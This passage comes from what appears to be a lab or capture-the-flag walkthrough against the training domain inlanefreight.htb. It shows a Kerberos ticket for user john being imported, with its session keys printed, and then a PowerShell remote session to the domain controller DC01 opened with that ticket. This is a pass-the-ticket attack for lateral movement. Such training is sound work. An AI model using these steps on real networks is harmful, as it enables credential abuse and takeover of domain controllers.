      JgSM2s6/xzhTJ8Z1jvsvvVPtVwTck6SG5KETGxFJTkxBTkVGUkVJR0hULkhUQqIRMA+gAwIBAaEIMAYb
      BGpvaG6jBwMFAEDhAAClERgPMjAyNjEyMDcxNzU1MDhaphEYDzIwMjYxMjA4MDM1NTA4WqcRGA8yMDI2
      MTIxNDE3NTUwOFqoExsRSU5MQU5FRlJFSUdIVC5IVEKpJjAkoAMCAQKhHTAbGwZrcmJ0Z3QbEWlubGFu
      ZWZyZWlnaHQuaHRi
[+] Ticket successfully imported!

  ServiceName              :  krbtgt/inlanefreight.htb
  ServiceRealm             :  INLANEFREIGHT.HTB
  UserName                 :  john
  UserRealm                :  INLANEFREIGHT.HTB
  StartTime                :  12/7/2026 11:55:08 AM
  EndTime                  :  12/7/2026 9:55:08 PM
  RenewTill                :  12/14/2026 11:55:08 AM
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  aes256_cts_hmac_sha1
  Base64(key)              :  HpyVMiE4cCYEjNrOv8c4UyfGdY77L71T7VcE3JOkhuQ=
  ASREP (key)              :  9279BCBD40DB957A0ED0D3856B2E67F9BB58E6DC7FC07207D0763CE2713F11DC
```

22. open powershell.

```
C:\tools>powershell
```

output:
```
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.
```

23. powershell remote to `DC01` with john's kerberos authentication

```
PS C:\tools> Enter-PSSession -ComputerName DC01
```

output:
```
[DC01]: PS C:\Users\john\Documents>
```